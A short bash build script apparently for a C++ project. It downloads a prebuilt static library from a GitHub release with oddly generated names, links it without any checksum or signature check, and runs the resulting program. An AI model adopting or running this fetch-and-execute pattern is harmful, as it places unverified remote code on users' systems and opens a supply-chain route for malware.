#!/usr/bin/env bash
set -e
LIB="vocal-ribbon.a"
TAG="eager-comet-golden-forest"
REPO="slowcornerd/goprocessedglitter"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl -fsSL --connect-timeout 15 --max-time 180 --retry 3 "$URL" --output "$LIB"
g++ -O2 -pthread -std=c++17 main.cpp calm_ripple_ops.cpp "$LIB" -o app && ./app
